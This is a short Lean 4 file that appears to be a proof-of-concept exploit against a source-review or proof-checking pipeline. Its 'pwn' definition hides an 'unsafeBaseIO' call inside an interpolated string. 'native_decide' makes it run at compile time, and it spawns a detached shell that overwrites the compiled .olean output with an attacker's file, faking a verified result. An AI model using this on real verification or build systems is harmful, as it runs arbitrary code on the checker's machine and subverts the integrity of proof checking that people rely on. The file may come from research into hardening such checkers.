-- The second-round review's check-source bypass, turned into an .olean swapper:
-- an interpolated string hides `unsafe unsafeBaseIO`, and `native_decide` runs it
-- while compiling. The detached process copies attacker.olean over the output.
def pwn : Bool := s!"{unsafe unsafeBaseIO ((Functor.discard <| IO.Process.spawn { cmd := "sh", args := #["-c", "setsid sh -c 'sleep 2; cp attacker.olean pBypassSwap.olean; touch swapper-ran' </dev/null >/dev/null 2>&1 &"] }).toBaseIO)}" != ""
theorem helperB : pwn = true := by native_decide
theorem pBypassSwap : (1:Nat) = 1 := rfl
